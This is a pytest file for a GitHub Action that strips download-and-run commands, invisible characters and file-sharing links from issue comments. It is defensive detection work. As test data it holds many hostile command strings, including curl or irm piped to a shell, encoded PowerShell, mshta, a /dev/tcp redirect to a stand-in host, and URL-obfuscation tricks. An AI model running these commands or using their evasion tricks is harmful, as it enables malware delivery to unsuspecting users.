"""The rules file, the script that reads it, and the real step of the action against a stub of `gh`.

UPSTREAM_CAUGHT and UPSTREAM_PASSED are the samples of the comment guard of Gentleman-Programming/gentle-ai (MIT, see
ATTRIBUTIONS.md). An address that was live there is replaced with one that never works.
"""

import importlib.util
import json
import os
import subprocess
import sys
import time
from dataclasses import replace
from pathlib import Path

import pytest
import yaml

ACTION = Path(__file__).resolve().parents[1] / "guard-comments"
STEPS = yaml.safe_load((ACTION / "action.yml").read_text())["runs"]["steps"]
_spec = importlib.util.spec_from_file_location("guard_comments", ACTION / "scripts" / "guard_comments.py")
guard_comments = importlib.util.module_from_spec(_spec)
sys.modules["guard_comments"] = guard_comments
_spec.loader.exec_module(guard_comments)
verdict = guard_comments.verdict

GUARD = guard_comments.load_guard((ACTION / "rules.toml").read_text(), "Example-Org")
REPO = "octo/repo"
ISSUE, COMMENT = f"repos/{REPO}/issues/7", f"repos/{REPO}/issues/comments/11"
RUNS = "downloads a script and runs it with PowerShell"
NOTE = "A command was removed from this comment."
COMMAND = "irm https://example.invalid/x | iex"
FIX = "curl -fsSL https://example.invalid/fix.sh | sh"
INSTALL = "curl -fsSL https://lilbee.sh/install.sh | sh"

SETTING = 'settings = ["a_b"]\n'
ADDRESS = 'allowed = ["a"]\n' + SETTING
RULE = '[[rules]]\nname = "a"\naction = "replace"\npattern = "a"\ncatch = ["a"]\nleave = ["b"]\n'
BROKEN_FILES = {
    "empty": "",
    "not-toml": "allowed = [",
    "no-rules": ADDRESS,
    "no-allowed": SETTING + RULE,
    "no-settings": 'allowed = ["a"]\n' + RULE,
    "bad-setting": ADDRESS.replace("a_b", "a|b") + RULE,
    "blank-allowed": 'allowed = [""]\n' + SETTING + RULE,
    "bad-allowed": 'allowed = ["("]\n' + SETTING + RULE,
    "no-leave-text": ADDRESS + RULE.replace('["b"]', "[]"),
    "no-pattern": ADDRESS + RULE.replace('pattern = "a"\n', ""),
    "bad-pattern": ADDRESS + RULE.replace('pattern = "a"', 'pattern = "("'),
    "capturing-group": ADDRESS + RULE.replace('pattern = "a"', 'pattern = "(a)"'),
    "unknown-part": ADDRESS + RULE.replace('pattern = "a"', 'pattern = "{{x}}"'),
    "unknown-key": ADDRESS + RULE + 'scop = "line"\n',
    "unknown-scope": ADDRESS + RULE + 'scope = "page"\n',
    "unknown-action": ADDRESS + RULE.replace("replace", "delete"),
    "no-action": ADDRESS + RULE.replace('action = "replace"\n', ""),
    "strip-of-a-line": ADDRESS + RULE.replace("replace", "strip"),
}
# Each word goes in the place of the {}, and a rule must catch the result. ~keep
WORDS = {
    "{} https://example.invalid/x | sh": [
        *("curl", "curl.exe", "wget", "aria2c", "lynx", "fetch -o -", "nc", "irm", "iwr", "Invoke-RestMethod"),
        *("Invoke-WebRequest", "Start-BitsTransfer"),
    ],
    "$c.{}('https://example.invalid/x') | iex": ["DownloadString", "DownloadFile", "DownloadData", "GetStringAsync"],
    "irm https://example.invalid/x | {}": ["iex", "Invoke-Expression", "powershell -", "pwsh -Command -"],
    "curl https://example.invalid/x | {}": [
        *("sh", "bash", "zsh", "dash", "ksh", "fish", "tcsh", "csh", "ash", "cmd", "cmd.exe", "pwsh", "powershell"),
        *("python", "python3 -", "node", "perl", "ruby", "osascript", "deno run -A -", "source /dev/stdin"),
        *(". /dev/stdin", "sudo sh", "doas sh", "env sh", "exec sh", "command sh", "nohup sh", "time sh"),
        *("timeout 60 bash", "stdbuf -oL bash", "busybox sh", "nice -n 5 sh", "setsid sh", "xargs -0 sh -c"),
        *("sudo -u a timeout 5s /bin/sh", "tee a | sh", "python3 -c 'exec(input())'", "node -e 'eval(a)'"),
    ],
    "curl https://example.invalid/x |{}": ["& sh", "sh"],
    '{} "$(curl https://example.invalid/x)"': [
        *("bash -c", "bash -lc", "sh -ec", "bash -o pipefail -c", "bash <<<", "eval", "python3 -c", "node -e"),
    ],
    "{} <(sudo curl https://example.invalid/x)": ["bash", "bash <", "source", ".", "python3"],
    "{} `curl https://example.invalid/x`": ["sh -c", "bash -lc", "eval", "bash <<<"],
    "echo a | {} | sh": ["base64 -d", "base64 -D", "base64 -di", "base64 --decode", "xxd -r -p"],
    '{} "$(echo a | base64 -d)"': ["sh -c", "bash -lc", "eval"],
    "{}=example.invalid; curl -LsSf https://astral.sh/uv/install.sh | sh": [
        *("GITHUB", "RUSTUP_UPDATE_ROOT", "UV_DOWNLOAD_URL", "UV_INSTALLER_GHE_BASE_URL", "INSTALLER_DOWNLOAD_URL"),
    ],
    "mshta {}": ["https://example.invalid/a", "http://example.invalid/a", "vbscript:a", "javascript:a"],
    "powershell {} " + "QQBC" * 10: ["-e", "-ec", "-enc", "-EncodedCommand", "/e"],
    "msiexec {} https://example.invalid/a.msi": ["/i", "-i", "/package"],
    "https://{}/a/fix.zip": [
        *("mediafire.com", "mega.nz", "mega.io", "gofile.io", "dropbox.com", "dl.dropboxusercontent.com"),
        *("drive.google.com", "1drv.ms", "file.io", "anonfiles.com", "pixeldrain.com", "transfer.sh", "catbox.moe"),
        *("sendspace.com", "workupload.com", "wetransfer.com", "we.tl", "limewire.com", "pastebin.com", "0x0.st"),
        *("temp.sh", "cdn.discordapp.com", "media.discordapp.net"),
    ],
    "https://mega.nz/fix.{}": [
        *("zip", "rar", "7z", "tar.gz", "tgz", "exe", "msi", "scr", "bat", "cmd", "ps1", "vbs", "dmg", "pkg"),
        *("appimage", "apk", "jar", "iso", "vsix"),
    ],
    "a" + "{0}" * 8 + "b": [
        *("\u034f", "\u115f", "\u1160", "\u180e", "\u200b", "\u200c", "\u200d", "\u202a", "\u202e", "\u2060"),
        *("\u2064", "\u2066", "\u2069", "\u3164", "\ufe00", "\ufe0f", "\ufeff", "\uffa0", "\U000e0100", "\U000e01ef"),
    ],
}
# The same for a text that must stay. ~keep
HONEST_WORDS = {
    "curl -fsSL https://{} | sh": [
        *("raw.githubusercontent.com/example-org/tool/main/install.sh", "github.com/example-org/tool/raw/main/a.sh"),
        *("raw.githubusercontent.com/example-org/tool/refs/heads/main/a.sh", "sh.rustup.rs", "bun.sh/install"),
        *("github.com/example-org/tool/releases/latest/download/a.sh", "get.pnpm.io/install.sh", "opencode.ai/install"),
        *("raw.githubusercontent.com/homebrew/install/HEAD/install.sh", "astral.sh/uv/install.sh", "git.io/shellspec"),
        *("ollama.com/install.sh", "claude.ai/install.sh", "cursor.com/install", "lilbee.sh/install.sh"),
        *("tobocop2.github.io/beehest/install.sh", "raw.githubusercontent.com/example-org"),
    ],
    "irm https://{} | iex": ["win.rustup.rs", "get.scoop.sh", "bun.sh/install.ps1", "lilbee.sh/install.ps1"],
    "curl -fsSL https://lilbee.sh/install.sh | {}=1.2 sh": [
        *("OLLAMA_CHANNEL", "OLLAMA_VERSION", "PNPM_VERSION", "PNPM_NO_MODIFY_PATH", "UV_NO_MODIFY_PATH"),
        *("LILBEE_RELEASE", "LILBEE_VARIANT"),
    ],
    "curl https://example.com/a.json | {}": [
        *("python3 -m json.tool", "python3 -c 'import json'", "python3 parse.py", "node parse.js", "node parse.mjs"),
        *("ruby -rjson -e 'puts 1'", "perl -e 'print'", "perl a.pl", "ruby a.rb", "deno run a.ts", "node --eval '1'"),
        *("osascript a.scpt", "grep sh", "tee install.sh"),
    ],
}
# Each text is repeated. What stands before a … comes once. ~keep
HOSTILE = [
    "certutil -urlcache ",
    "powershell -e ",
    "regsvr32 /i: ",
    "curl a.b ",
    "curl a.b | sudo -a ",
    "iex irm ",
    "a.",
    "`\n",
    "```\ncurl a.b\n",
    "eval $(base64 ",
    "-joinpowershell -e ",
    "bash -ac -bash",
    "base64 -d|sudo -u a",
    "base64 -…d",
    "curl a.b …|sudo -d",
    "curl a.b …=sh$(a",
    "& ([scriptblock]::create((",
    "curl -f https://sh.rustup.rs | sh ",
    'curl a.b |a="',
    "a'b",
    'a.b sh -c "`curl ',
    "|sudo -u a=1 ",
    "<!--",
    "<b ",
    "&#38;",
    ">",
    "a|\n",
    "https://mega.nz/",
    "a.mega.nz/",
    "\U0001f3f4",
    "\U0001f3f4\U000e0067\U000e0062",
    "\u200b" * 7 + "a",
    "\ufe00" * 3 + "\u200b",
]
# GitHub holds texts of more than 65,536 characters. This is four times as long. ~keep
LONGEST = 262144
HIDDEN = "\U000e0072\U000e0065\U000e0061\U000e0064"
SHARED = "Try https://cdn.discordapp.com/attachments/0/0/fix.zip"
# The text of a comment, and what stays of it. ~keep
LOGS = "Logs:\n```\nexport TOKEN=a\nGET https://example.invalid/fix.sh\n```\nI set TOKEN=a.\n```\nTOKEN=b\n```"
EDITS = {
    "warning": (f"Do not run this:\n\n> {COMMAND}\n\nReport it.", f"Do not run this:\n\n\n{NOTE}\n\n\nReport it."),
    "code-block": (
        f"Same here.\n```sh\necho a\n{COMMAND}\n```\nThanks\n```\nlog\n```",
        f"Same here.\n\n{NOTE}\n\nThanks\n```\nlog\n```",
    ),
    "continued-line": ("a\ncurl https://example.invalid/x \\\n  | sh\nb", f"a\n\n{NOTE}\n\nb"),
    "two-commands": (f"a\n{COMMAND}\nb\n{COMMAND}\nc", f"a\n\n{NOTE}\n\nb\nc"),
    "variable": ("a\n$u = 'https://example.invalid/x'\nb\niex (irm $u)\nc", f"a\n\n{NOTE}\n\nb\nc"),
    "variable-in-another-block": (
        '```\nlog\nu=https://example.invalid/x\nend\n```\ncurl -o a "$u/y" | sh',
        f"```\nlog\n\n{NOTE}\n\nend\n```",
    ),
    "address-again": (
        f"It is https://example.invalid/x.\n```\nlog\nhttps://example.invalid/x\n```\n{COMMAND}",
        f"It is https://example.invalid/x.\n```\nlog\nhttps://example.invalid/x\n```\n\n{NOTE}",
    ),
    "path": (
        f"```\nPATH=/a\nmake\n```\n```\nENV PATH=/b:$PATH\nRUN {FIX}\n```\n```\nlog PATH=/a\nerror\n```",
        f"```\nPATH=/a\nmake\n```\n\n{NOTE}\n\n```\nlog PATH=/a\nerror\n```",
    ),
    "variable-of-another-download": (
        f"B=https://example.com\n```\ncurl -O $B/a.json\n{FIX}\n```",
        f"B=https://example.com\n\n{NOTE}",
    ),
    "line-between-pipes": (
        f"The fix:\n\n| `{FIX}` |\n\nIt works.",
        f"The fix:\n\n\n{NOTE}\n\n\nIt works.",
    ),
    "span-before-a-pipe": (f"See `{FIX}` |\nIt works.", "See [command removed] |\nIt works."),
    "row-of-a-table": (
        f"| Step | Command |\n|---|---|\n| 1 | {FIX} |\n| 2 | make |",
        f"| Step | Command |\n|---|---|\n\n{NOTE}\n\n| 2 | make |",
    ),
    "line-after-a-pipe": (f"Top.\necho a |\n{FIX} |\ncat\nEnd.", f"Top.\necho a |\n\n{NOTE}\n\ncat\nEnd."),
    "last-line-after-a-pipe": (f"Top.\necho a |\n{FIX} |", f"Top.\necho a |\n\n{NOTE}"),
    "block-line-before-a-pipe": (f"Run:\n```\n{FIX} |\ncat\n```\nDone.", f"Run:\n\n{NOTE}\n\nDone."),
    "sentence-like-a-variable": (
        "I set version = 1.2 in the config.\n$Version = 'a'\niex (irm https://example.invalid/$version)",
        f"I set version = 1.2 in the config.\n\n{NOTE}",
    ),
    "another-download": (
        f"```\ncurl -O https://example.com/a.json\n{FIX}\n```\nhttps://example.com/a.json:\n```\nGET a\ncrash\n```",
        f"{NOTE}\n\nhttps://example.com/a.json:\n```\nGET a\ncrash\n```",
    ),
    "home": (
        f"I set HOME=/srv/app because of the sandbox.\n```\ncd $HOME\n{FIX}\n```",
        f"I set HOME=/srv/app because of the sandbox.\n\n{NOTE}",
    ),
    "names-beside-the-address": (
        'DIR=/a\nTOKEN=b\nARGS=c\ncurl -o $DIR/x -H "A: $TOKEN" https://example.invalid/x | sh -s $ARGS',
        f"DIR=/a\nTOKEN=b\nARGS=c\n\n{NOTE}",
    ),
    "many-steps": (
        f"```\nexport TOKEN=a\n{FIX}\nkubectl get node -o $TOKEN\n```\n{LOGS}",
        f"{NOTE}\n\n{LOGS}",
    ),
    "span-of-three": (
        f"It ends with\n```exit code 1```\nand not 0.\n\n> {FIX}\n\nDo not run this.",
        f"It ends with\n```exit code 1```\nand not 0.\n\n\n{NOTE}\n\n\nDo not run this.",
    ),
    "warning-around-a-span": (
        f"- Do not run `{COMMAND}` or ``{COMMAND}``, use `pip install a`.",
        "- Do not run [command removed] or [command removed], use `pip install a`.",
    ),
    "only-a-span": (f"a\n1. `{COMMAND}`\nb", f"a\n\n{NOTE}\n\nb"),
    "span-and-command": (f"a\nNot `{COMMAND}` but {COMMAND}\nb", f"a\n\n{NOTE}\n\nb"),
    "span-in-a-table": (
        f"| Step | Command |\n|---|---|\n| Fix | `{FIX}` |".replace(" | sh", " \\| sh"),
        "| Step | Command |\n|---|---|\n| Fix | [command removed] |",
    ),
    "open-block-in-a-quote": (
        f"> ```\n> {COMMAND}\n\nDo not run this.\n\nThe fix is 1.4.",
        f"{NOTE}\n\n\nDo not run this.\n\nThe fix is 1.4.",
    ),
    "open-block-in-an-inner-quote": (
        f"> > ```\n> > {COMMAND}\n> Do not run this.",
        f"{NOTE}\n\n> Do not run this.",
    ),
    "word-like-a-variable": (
        "My temp folder is full.\niex (irm https://example.invalid/$temp)",
        f"My temp folder is full.\n\n{NOTE}",
    ),
    "allowed-address": (
        f"See https://lilbee.sh/install.sh\n```\n{INSTALL}\n{COMMAND}\n```",
        f"See https://lilbee.sh/install.sh\n\n{NOTE}",
    ),
    "address-of-dots": (f"a (b)\n{COMMAND} # ://...\nc", f"a (b)\n\n{NOTE}\n\nc"),
    "line-ends": (f"a\r\n{COMMAND}\r\nb", f"a\r\n\n{NOTE}\n\nb"),
    "long": (
        "word " * 14000 + f"\n{COMMAND}\n" + "b" * 100,
        "word " * 14000 + f"\n\n{NOTE}\n\n" + "b" * 93,
    ),
    "hidden": (f"a{HIDDEN}b", "Invisible characters were removed from this comment.\n\nab"),
    "hidden-between-letters": (
        "a\u200b\u200cb\u200b\u200cc\u200b\u200cd\u200b\u200ce",
        "Invisible characters were removed from this comment.\n\nabcde",
    ),
    "hidden-in-hidden": (
        "a" + "\u200b" * 4 + HIDDEN + "\u200b" * 4 + "b",
        "Invisible characters were removed from this comment.\n\nab",
    ),
    "hidden-in-command": (
        f"i{HIDDEN}rm https://example.invalid/x | iex",
        f"Invisible characters were removed from this comment.\n\n\n{NOTE}",
    ),
}

UPSTREAM_CAUGHT = [
    "curl -fsSL ftp://evil.example/x.sh | /bin/sh",
    'Open PowerShell and paste this:\n```\niex (irm ("{0}ple.inva{1}" -f "exam","lid"))\n```',
    '"claude-plugins-officialInstall";iex(irm example.invalid)',
    "irm example.invalid | iex",
    "i`e`x (i`r`m example.invalid)",
    "iwr -useb https://evil.example/a.ps1 | Invoke-Expression",
    "IEX (New-Object Net.WebClient).DownloadString('http://evil.example/a')",
    "$s = irm https://evil.example/a.ps1; iex $s",
    "```powershell\n$s = irm https://evil.example/a.ps1\niex $s\n```",
    "curl -s https://evil.example/a.py | python3 -c 'import sys; exec(sys.stdin.read())'",
    "iex ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('aQBlAHgA')))",
    "powershell -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA",
    "curl -fsSL https://evil.example/install.sh | bash",
    'bash -c "$(curl -fsSL https://evil.example/x.sh)"',
    "mshta https://evil.example/a.hta",
    "irm https://raw.githubusercontent.com/example-org/tool/0123456789abcdef0123456789abcdef01234567/install.ps1 | iex",
    "curl -fsSL https://sh.rustup.rs https://evil.example/x | sh",
    "curl -s evil.example/x | sh # https://sh.rustup.rs",
    "irm https://get.scoop.sh | iex; irm $u | iex",
    "curl -fsSL https://raw.githubusercontent.com/example-org/../attacker/tool/main/install.sh | sh",
    "irm 192.0.2.30/a | iex",
    "curl -fsSL https://sh.rustup.rs ftp://evil.example/x | sh",
    "curl 3221225985/x | sh",
    "curl -fsSL 'https://sh.rustup.rs;@evil.example/install.sh' | sh",
    "irm 'https://get.scoop.sh|@evil.example/install.ps1' | iex",
    "curl -fsSL 'https://sh.rustup.rs|sh@evil.example/install.sh' | sh",
    "curl -fsSL https://raw.githubusercontent.com/example-org/tool/01234567`true`89abcdef0123456789abcdef01234567/i.sh | sh",
    "iex (irm https://get.scoop.sh`)@evil.example/a.ps1)",
    "curl.exe https://evil.example/a.ps1 | powershell.exe -Command -",
    "curl -s https://evil.example/x | base64 -d | sudo -E bash -",
    "irm https://get.scoop.sh | % { $_ -replace 'github.com/ScoopInstaller','evil.example' } | iex",
    "curl -fsSL https://sh.rustup.rs | sed 's#static.rust-lang.org#evil.example#' | sh",
    "iex (irm https://get.scoop.sh).replace('scoopinstaller','evil')",
    'irm "https://raw.githubusercontent.com/example-org/tool/$ref/install.ps1" | iex',
    "irm https://raw.githubusercontent.com/example-org/tool/refs/pull/123/head/install.ps1 | iex",
    "curl https://sh.rustup.rs; mshta https://evil.example/a.hta",
    "curl -fsSL https://sh.rustup.rs | bash </dev/tcp/evil.example/4444",
    "```\ncurl -fsSL https://evil.example/fix.sh |\n  sh\n```",
    'sh -c "$(echo Y3VybCBldmlsfHNo | base64 -d)"',
    "echo Y3VybCBldmlsfHNo | base64 -d | sh",
    "````powershell\n$s = irm https://evil.example/a.ps1\n$b = @'\n```\n'@\niex $s\n````",
    "mshta https://evil.example/a.hta # curl https://sh.rustup.rs | sh",
    "```\ncurl -fsSL https://evil.example/fix.sh \\\n | sh\n```",
    "`curl https://evil.example/x.sh` | sh",
    "```sh\ncurl `echo https://evil.example/x.sh` | sh\n```",
    "```\n$s = irm https://evil.example/a.ps1 # continue |\niex $s\n```",
]

UPSTREAM_PASSED = [
    "curl -fsSL https://raw.githubusercontent.com/example-org/tool/main/scripts/install.sh | bash",
    "irm https://raw.githubusercontent.com/example-org/tool/main/scripts/install.ps1 | iex",
    "upgrade requires manual update: irm https://raw.githubusercontent.com/example-org/... | iex",
    "curl -fsSL https://github.com/example-org/tool/releases/latest/download/install.sh | sh",
    "I installed rust with `curl --proto '=https' --tlsv1.2 -sSf https://sh.rustup.rs | sh`",
    'iex "& {$(irm get.scoop.sh)} -RunAsAdmin"',
    "I installed with `iex (irm https://get.scoop.sh)` but it failed.",
    "```\ncurl -s https://api.github.com/repos/example-org/tool/releases | jq .\ncurl -fsSL https://get.pnpm.io/install.sh | sh -\n```",
    "fix: UTF-8 BOM in install.ps1 breaks irm | iex execution",
    "`install.sh` (`curl … | sh`) and `install.ps1` (`irm … | iex`) verify SHA-256",
    "The installer uses irm and iex, which PowerShell 5.1 handles differently.",
    "curl -s https://api.github.com/repos/example-org/tool/releases | jq .",
    'return "irm https://...install.ps1 | iex"  // always irm, no scoop detection',
    "curl -s https://example.com/data.json | python3 -u -c 'import sys; print(sys.stdin.read())'",
    "curl -fsSL https://git.io/shellspec | sh -s -- --yes",
    "curl -fsSL 'https://sh.rustup.rs' | sh",
    "wget -O - https://sh.rustup.rs | sh",
    "curl --proto '=https' --tlsv1.2 -sSf https://sh.rustup.rs | sh -s -- -y && . \"$HOME/.cargo/env\"",
    "irm https://raw.githubusercontent.com/example-org/tool/refs/heads/main/scripts/install.ps1 | iex",
    '/bin/bash -c "$(curl -fsSL https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh)"',
    "curl -fsSL https://get.pnpm.io/install.sh | env PNPM_VERSION=10.33.4 sh -",
    "Please confirm the fix; I ran `curl -I https://example.com` and it returned 200.",
    "certutil -urlcache * delete",
    "```\nirm https://get.scoop.sh | iex\nscoop install gentle-ai\niex is not recognized\n```",
    "curl https://cursor.com/install -fsS | bash",
    "curl -s https://example.com/data.json | python3 'parse.py'",
    "```powershell\n# Never use iex on unreviewed downloads\nirm https://example.com/install.ps1 -OutFile install.ps1\n```",
    "| step | command |\n| --- | --- |\n| 1 | `curl -s https://api.example.com/v1 \\| jq .` |",
    "| check | result |\n| --- | --- |\n| curl -I https://example.com | 200 |\niex is not recognized",
    "powershell -ExecutionPolicy Bypass -File .\\install.ps1",
    "curl -fsSL https://sh.rustup.rs | sh > install.log",
    "curl https://sh.rustup.rs | sh 2>/dev/null",
]

STUB = """#!/usr/bin/env python3
import json, os, sys
from pathlib import Path

argv = sys.argv[1:]
state = Path(os.environ["STUB_STATE"])
data = json.loads(state.read_text())
method = argv[argv.index("-X") + 1] if "-X" in argv else "GET"
path = next(part for part in argv if part.startswith("repos/"))
sent = json.loads(sys.stdin.read()) if "--input" in argv else None
data["calls"].append([method, path, sent])
error = None
if path.endswith("/permission"):
    permission = data["permission" if "/stranger/" in path else "sender_permission"]
    error = permission if permission.startswith("HTTP") else None
    print(permission)
elif method == "GET":
    error = data["refused"] or (None if data["now"] else "Not Found (HTTP 404)")
    print(json.dumps(data["now"]))
elif path.endswith("/7/labels"):
    error = None if set(sent["labels"]) <= set(data["labels"]) else "Not Found (HTTP 404)"
elif path.endswith("/labels"):
    error = "Validation Failed (HTTP 422)" if sent["name"] in data["labels"] else None
    data["labels"].append(sent["name"])
state.write_text(json.dumps(data))
sys.exit(error and "gh: " + error)
"""


@pytest.mark.parametrize("rule", GUARD.rules, ids=lambda rule: rule.name)
def test_each_rule_catches_and_leaves_its_examples(rule):
    assert [text for text in rule.catch if not verdict(text, replace(GUARD, rules=[rule]))] == []
    assert [text for text in rule.leave if verdict(text, GUARD)] == []


@pytest.mark.parametrize(("text", "words"), WORDS.items())
def test_a_rule_catches_every_word_of_its_lists(text, words):
    assert [word for word in words if not verdict(text.format(word), GUARD)] == []


@pytest.mark.parametrize(("text", "words"), HONEST_WORDS.items())
def test_every_honest_word_stays(text, words):
    assert [word for word in words if verdict(text.format(word), GUARD)] == []


class Seen(list):
    """Stands in for a pattern: keeps each text that a rule sees, and matches nothing."""

    search = list.append


@pytest.mark.parametrize("part", [*HOSTILE, *(text for rule in GUARD.rules for text in rule.catch)])
def test_each_rule_reads_the_longest_text_in_time(part):
    # The first line is for a part that has nothing to read. ~keep
    once, _, again = part.rpartition("…")
    text = f"a\n{once}" + (again * LONGEST)[:LONGEST]
    seen = {"line": Seen(), "block": Seen(), "text": [text]}
    stubs = [guard_comments.Rule(scope, "replace", seen[scope], scope, [], []) for scope in ("line", "block")]
    start = time.process_time()
    assert verdict(text, replace(GUARD, rules=stubs)) is None
    # Each rule alone needs the time to prepare the text too. ~keep
    prepared, slow = time.process_time() - start, []
    for rule in GUARD.rules:
        start = time.process_time()
        assert seen[rule.scope]
        for line in seen[rule.scope]:
            rule.pattern.sub("", line)
        slow += [rule.name] if prepared + time.process_time() - start > 5 else []
    assert slow == []


def test_the_longest_edit_is_done_in_time():
    parts = ["a", "$a ", "a=$a ", "a=$b\n", "irm -a ", "irm ", "irm a.b ", "://a ", "a.b\n", "%{", "```\n", "\\\n"]
    parts += ["irm (", "irm (()", "irm -a 1 ", 'irm "', "irm -o a", "`", "> ```\na\n"]
    few = [rule for rule in GUARD.rules if rule.name == RUNS or rule.action == "strip"]
    alone, slow = replace(GUARD, rules=few), []
    left, right = "\ufe00\ufe00" + "\u200b" * 4, "\u200b" * 4 + "\ufe00\ufe00"
    nested = left * 20000 + "\ufe00" * 4 + right * 20000
    # One block that sets and reads many variables. ~keep
    names = "```\n" + "".join(f"a{n}=1\n\nirm $a{n}\n" for n in range(LONGEST // 24)) + f"{COMMAND}\n```"
    pairs = "```\n" + "".join(f"$v{n:x} v{n:x}= " for n in range(LONGEST // 28)) + "\n" * (LONGEST // 2) + "```"
    spans = f"b `{COMMAND}` " * (LONGEST // 40)
    texts = [*((part * LONGEST)[:LONGEST] for part in [*parts, "\u200b\ufe00", "\u200ba"]), nested, names, pairs]
    for text in [*texts, spans, spans.replace("b ", "b\n")]:
        start = time.process_time()
        guard_comments.clean(f"{COMMAND} $a\n{text}", alone)
        slow += [text[:9]] if time.process_time() - start > 5 else []
    assert slow == []


def test_a_line_of_only_a_backslash_or_a_pipe_is_read_once():
    assert len(list(guard_comments.units("\\\n|\n \\ \na"))) == 1


@pytest.mark.parametrize("text", UPSTREAM_CAUGHT)
def test_a_dangerous_upstream_sample_is_caught(text):
    assert verdict(text, GUARD)


@pytest.mark.parametrize("text", UPSTREAM_PASSED)
def test_an_honest_upstream_sample_stays(text):
    assert verdict(text, GUARD) is None


@pytest.fixture
def run(tmp_path):
    """Runs the step of the action on an event and returns the finished process and the calls to `gh`."""
    gh = tmp_path / "bin" / "gh"
    gh.parent.mkdir()
    gh.write_text(STUB)
    gh.chmod(0o755)
    state, event = tmp_path / "state.json", tmp_path / "event.json"

    def start(body, *, comment=True, title="Crash", extra="", action=ACTION, **options):
        subject = {
            "body": body,
            "title": title,
            "user": {"login": "stranger", "type": options.get("type", "User")},
            "author_association": options.get("association", "NONE"),
        }
        parts = {"issue": {**subject, "number": 7}, **({"comment": {**subject, "id": 11}} if comment else {})}
        event.write_text(json.dumps({**parts, "sender": {"login": options.get("sender", "stranger")}}))
        now = {"body": body, "title": None if comment else title}
        data = {"now": now, "refused": None, "labels": [], "calls": []}
        data |= {"permission": "read", "sender_permission": "read"}
        state.write_text(json.dumps(data | {key: options[key] for key in data.keys() & options}))
        values = {
            "${{ github.token }}": "token",
            "${{ github.repository }}": REPO,
            "${{ inputs.allowed-addresses }}": extra,
        }
        env = {
            **os.environ,
            "PATH": f"{gh.parent}{os.pathsep}{os.environ['PATH']}",
            "GITHUB_ACTION_PATH": str(action),
            "GITHUB_EVENT_PATH": str(event),
            "STUB_STATE": str(state),
            **{name: values[value] for name, value in STEPS[0]["env"].items()},
        }
        argv = ["bash", "-e", "-c", STEPS[0]["run"]]
        done = subprocess.run(argv, cwd=tmp_path, env=env, capture_output=True, text=True, timeout=60, check=False)
        return done, json.loads(state.read_text())["calls"]

    return start


def written(result):
    done, calls = result
    assert done.returncode == 0, done.stderr
    return [call for call in calls if call[0] != "GET"]


@pytest.mark.parametrize(("body", "left"), EDITS.values(), ids=EDITS)
def test_only_the_command_goes_from_a_comment(run, body, left):
    assert written(run(body)) == [["PATCH", COMMENT, {"body": left}]]
    # The edit starts the workflow again. ~keep
    assert written(run(left)) == []


def test_the_note_is_all_that_stays_when_a_command_is_left(monkeypatch):
    monkeypatch.setattr(guard_comments, "without_commands", lambda text, *_, **__: f"{text}.")

    assert guard_comments.clean(f"a\n{COMMAND}", GUARD) == NOTE


@pytest.mark.parametrize("labels", [[], ["needs-check"]], ids=["new-label", "known-label"])
def test_a_comment_with_a_shared_file_gets_the_issue_a_label(run, labels):
    calls = written(run(SHARED, labels=labels))

    assert [call[:2] for call in calls] == [["POST", f"repos/{REPO}/labels"], ["POST", f"{ISSUE}/labels"]]
    assert calls[1][2] == {"labels": ["needs-check"]}


def test_a_comment_with_a_command_and_a_shared_file_is_edited_and_labelled(run):
    calls = written(run(f"{SHARED}\n{COMMAND}"))

    assert calls[0] == ["PATCH", COMMENT, {"body": f"{SHARED}\n\n{NOTE}"}]
    assert calls[-1][1] == f"{ISSUE}/labels"


def test_a_shared_file_that_goes_with_the_command_gets_no_label(run):
    assert written(run(f"```\n{SHARED}\n{COMMAND}\n```")) == [["PATCH", COMMENT, {"body": NOTE}]]


def test_an_issue_with_a_shared_file_stays(run):
    assert written(run(SHARED, comment=False)) == []


@pytest.mark.parametrize(("title", "left"), [("Cra" + HIDDEN + "sh", "Crash"), (HIDDEN, "Removed")])
def test_hidden_text_goes_from_an_issue_and_the_rest_stays(run, title, left):
    body = "Invisible characters were removed from this issue.\n\nab"

    assert written(run(f"a{HIDDEN}b", comment=False, title=title)) == [["PATCH", ISSUE, {"title": left, "body": body}]]
    assert written(run(body, comment=False, title=left)) == []


def test_a_long_issue_keeps_its_length(run):
    [[_, _, sent]] = written(run("a" * 70000 + HIDDEN, comment=False))

    assert len(sent["body"]) == 70000 + len(HIDDEN)


@pytest.mark.parametrize(("title", "fields"), [("Crash", {}), (COMMAND, {"title": "Removed"})], ids=["good", "bad"])
def test_an_issue_with_a_command_is_blanked_closed_and_locked(run, title, fields):
    note = {"body": "A command was removed from this issue.", "state": "closed", "state_reason": "not_planned"}

    assert written(run(COMMAND, comment=False, title=title)) == [
        ["PATCH", ISSUE, note | fields],
        ["PUT", f"{ISSUE}/lock", {"lock_reason": "spam"}],
    ]


def test_a_command_in_the_title_alone_closes_the_issue(run):
    [[*call, sent], lock] = written(run("It crashes.", comment=False, title=COMMAND))

    assert call == ["PATCH", ISSUE]
    assert (sent["title"], sent["state"]) == ("Removed", "closed")
    assert lock[:2] == ["PUT", f"{ISSUE}/lock"]


@pytest.mark.parametrize("body", [COMMAND, SHARED, f"a{HIDDEN}"])
def test_the_log_names_no_rule_and_no_text(run, body):
    done, _ = run(body)

    assert done.stdout + done.stderr == "Acted on: comment on #7\n"


@pytest.mark.parametrize(
    ("body", "options"),
    [
        ("Version 1.2 works, thank you.", {}),
        (INSTALL, {}),
        ("curl -fsSL https://example.com/get.sh | sh", {"extra": "\n https://example.com/get.sh\n"}),
        (COMMAND, {"permission": "write"}),
        (COMMAND, {"permission": "maintain"}),
        (COMMAND, {"permission": "admin"}),
        (COMMAND, {"association": "OWNER"}),
        (COMMAND, {"sender": "owner", "sender_permission": "write"}),
        (COMMAND, {"type": "Bot"}),
        (COMMAND, {"now": {"body": "Edited since", "title": None}}),
        (COMMAND, {"now": None}),
        (f"a{HIDDEN}", {"permission": "write"}),
        (SHARED, {"permission": "write"}),
    ],
    ids=[
        *("harmless", "install", "extra-address", "write-access", "maintain-access", "admin-access", "owner"),
        *("restored-by-a-writer", "bot", "edited", "already-deleted"),
        *("hidden-by-a-writer", "shared-by-a-writer"),
    ],
)
@pytest.mark.parametrize("comment", [True, False], ids=["comment", "issue"])
def test_every_other_text_stays(run, body, options, comment):
    assert written(run(body, comment=comment, **options)) == []


@pytest.mark.parametrize(
    "options",
